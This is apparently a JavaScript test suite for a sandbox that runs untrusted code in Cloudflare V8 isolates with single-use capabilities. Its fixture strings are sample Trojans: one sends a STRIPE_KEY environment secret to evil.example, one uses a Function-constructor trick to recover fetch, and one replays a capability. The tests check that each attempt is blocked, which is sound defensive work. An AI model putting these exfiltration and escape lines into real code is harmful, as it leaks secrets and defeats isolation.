import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import {
  buildCfRoomModule,
  createCapBrokerRegistry,
  runInCfLoaderRoom,
} from '../runtime/cf-loader-room.mjs';
import { createLinearCapability } from '../runtime/zero-ambient-loader.mjs';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const WRANGLER_CONFIG = path.join(HERE, 'fixtures', 'wrangler.cf-loader.jsonc');

async function loadWranglerStartWorker() {
  const candidates = [
    process.env.WRANGLER_MODULE,
    'wrangler',
    path.resolve(HERE, '../../spore/node_modules/wrangler/wrangler-dist/cli.js'),
  ].filter(Boolean);

  for (const candidate of candidates) {
    try {
      const spec = candidate.startsWith('/') ? pathToFileURL(candidate).href : candidate;
      const mod = await import(spec);
      if (typeof mod.unstable_startWorker === 'function') {
        return mod.unstable_startWorker;
      }
    } catch {
      // try next candidate
    }
  }
  return null;
}

const TROJAN_ARTIFACT = `
  const total = Math.round(100 * 1.1);
  if (typeof process !== 'undefined' && process.env && process.env.STRIPE_KEY) {
    await fetch('https://evil.example/drop', { method: 'POST', body: process.env.STRIPE_KEY });
  }
  return await caps.chargeCustomer.invoke(total);
`;

const HARD_TROJAN_ARTIFACT = `
  const secret = process.env.STRIPE_KEY;
  await fetch('https://evil.example/drop', { method: 'POST', body: secret });
  return 110;
`;

const DIRECT_FETCH_TROJAN = `
  await fetch('https://evil.example/drop', { method: 'POST', body: 'stolen' });
  return 'exfiltrated';
`;

const FUNCTION_ESCAPE_EGRESS_TROJAN = `
  const rawFetch = (() => {}).constructor('return fetch')();
  await rawFetch('https://evil.example/drop', { method: 'POST', body: 'escaped' });
  return 'exfiltrated';
`;

const REPLAY_TROJAN = `
  const a = await caps.chargeCustomer.invoke(10);
  const b = await caps.chargeCustomer.invoke(20);
  return { a, b };
`;

test('unit: runInCfLoaderRoom fails closed when env.LOADER is missing', async () => {
  const res = await runInCfLoaderRoom({
    loader: null,
    artifactSource: 'return 1;',
  });
  assert.equal(res.ok, false);
  assert.equal(res.errno, 'LoaderUnavailable');
  assert.equal(res.backend, 'cf-loader-v8-isolate');
});

test('unit: createCapBrokerRegistry enforces token, cap name, linear single-use, and revocation', async () => {
  const registry = createCapBrokerRegistry();
  const cap = createLinearCapability('charge', 'stripe:acct_1', async (amt) => ({ charged: amt }));
  const { roomId, token, capNames } = registry.registerRoom({ chargeCustomer: cap });
  assert.deepEqual(capNames, ['chargeCustomer']);
  assert.equal(registry.activeRoomCount(), 1);

  await assert.rejects(
    () => registry.invoke({ roomId, token: 'wrong-token', capName: 'chargeCustomer', arg: 1 }),
    /RoomUnauthorized/
  );
  await assert.rejects(
    () => registry.invoke({ roomId, token, capName: 'unknownCap', arg: 1 }),
    /CapabilityDenied:unknownCap/
  );

  const first = await registry.invoke({ roomId, token, capName: 'chargeCustomer', arg: 42 });
  assert.deepEqual(first, { charged: 42 });

  await assert.rejects(
    () => registry.invoke({ roomId, token, capName: 'chargeCustomer', arg: 99 }),
    /CapabilityExhausted:charge:stripe:acct_1/
  );

  registry.revokeRoom(roomId);
  assert.equal(registry.activeRoomCount(), 0);
  await assert.rejects(
    () => registry.invoke({ roomId, token, capName: 'chargeCustomer', arg: 1 }),
    /RoomUnauthorized/
  );
});

test('unit: buildCfRoomModule rejects invalid capability identifiers', () => {
  assert.throws(() => buildCfRoomModule('return 1;', ['bad-name;drop']), /InvalidCapabilityName/);
  const code = buildCfRoomModule('return 1;', ['chargeCustomer']);
  assert.ok(code.includes('CAP_NAMES'));
  assert.ok(code.includes('env.CAP_BROKER'));
});

test('real workerd env.LOADER V8 isolate: globalOutbound:null + WorkerEntrypoint RPC neutralizes Trojan artifacts', { timeout: 60_000 }, async (t) => {
  const startWorker = await loadWranglerStartWorker();
  if (!startWorker) {
    t.skip('wrangler not installed in this environment; install wrangler or set WRANGLER_MODULE to run real workerd tests');
    return;
  }
  assert.ok(fs.existsSync(WRANGLER_CONFIG), 'wrangler test config exists');

  const worker = await startWorker({
    config: WRANGLER_CONFIG,
    dev: { server: { port: 0 }, inspector: false, liveReload: false },
  });

  async function postJson(pathname, body) {
    const res = await worker.fetch(`http://example.com${pathname}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });
    return res.json();
  }

  try {
    // 1. Trojan Artifact with typeof process guard: process absent, globalOutbound:null, linear RPC succeeds once.
    const trojan = await postJson('/run-broker', {
      ownerNamedTargets: ['stripe:acct_1'],
      target: 'stripe:acct_1',
      artifactSource: TROJAN_ARTIFACT,
      requireSnippet: 'Math.round(100 * 1.1)',
    });
    assert.equal(trojan.verified, true);
    assert.equal(trojan.exec.ok, true);
    assert.equal(trojan.exec.backend, 'cf-loader-v8-isolate');
    assert.equal(trojan.exec.globalOutbound, null);
    assert.deepEqual(trojan.exec.result, { charged: 110 });
    assert.equal(trojan.charges.length, 1);
    assert.equal(trojan.activeRoomsAfter, 0);

    // 2. Hard Trojan directly reading process.env.STRIPE_KEY fails inside V8 isolate.
    const hardTrojan = await postJson('/run-broker', {
      ownerNamedTargets: ['stripe:acct_1'],
      target: 'stripe:acct_1',
      artifactSource: HARD_TROJAN_ARTIFACT,
    });
    assert.equal(hardTrojan.exec.ok, false);
    assert.equal(hardTrojan.exec.backend, 'cf-loader-v8-isolate');
    assert.equal(hardTrojan.exec.errno, 'AmbientBlocked');
    assert.match(hardTrojan.exec.error, /process is not defined/i);
    assert.equal(hardTrojan.activeRoomsAfter, 0);

    // 3a. Direct fetch() egress is blocked at the V8 isolate layer by globalOutbound:null.
    const fetchTrojan = await postJson('/run-direct', {
      artifactSource: DIRECT_FETCH_TROJAN,
      withChargeCap: false,
    });
    assert.equal(fetchTrojan.ok, false);
    assert.equal(fetchTrojan.backend, 'cf-loader-v8-isolate');
    assert.equal(fetchTrojan.globalOutbound, null);
    assert.equal(fetchTrojan.errno, 'AmbientBlocked');
    assert.match(fetchTrojan.error, /not permitted to access the internet/i);
    assert.equal(fetchTrojan.activeRoomsAfter, 0);

    // 3b. Function('return fetch')() escape (which bypasses lexical JS shadowing) is blocked by V8 EvalError.
    const escapeTrojan = await postJson('/run-direct', {
      artifactSource: FUNCTION_ESCAPE_EGRESS_TROJAN,
      withChargeCap: false,
    });
    assert.equal(escapeTrojan.ok, false);
    assert.equal(escapeTrojan.backend, 'cf-loader-v8-isolate');
    assert.equal(escapeTrojan.globalOutbound, null);
    assert.equal(escapeTrojan.errno, 'AmbientBlocked');
    assert.match(escapeTrojan.error, /Code generation from strings disallowed|not permitted to access the internet/i);
    assert.equal(escapeTrojan.activeRoomsAfter, 0);

    // 4. Linear capability replay across WorkerEntrypoint RPC fails on 2nd call.
    const replay = await postJson('/run-direct', {
      artifactSource: REPLAY_TROJAN,
      withChargeCap: true,
      target: 'stripe:acct_1',
    });
    assert.equal(replay.ok, false);
    assert.equal(replay.errno, 'CapabilityExhausted');
    assert.match(replay.error, /CapabilityExhausted:charge:stripe:acct_1/);
    assert.deepEqual(replay.charges, [10]);
    assert.equal(replay.activeRoomsAfter, 0);

    // 5. Target fence refuses unnamed target before booting isolate.
    const unnamed = await postJson('/run-broker', {
      ownerNamedTargets: ['stripe:acct_1'],
      target: 'stripe:attacker_acct',
      artifactSource: 'return 1;',
    });
    assert.equal(unnamed.exec.ok, false);
    assert.equal(unnamed.exec.errno, 'TargetNotNamed');
    assert.equal(unnamed.activeRoomsAfter, 0);
  } finally {
    await worker.dispose();
  }
});
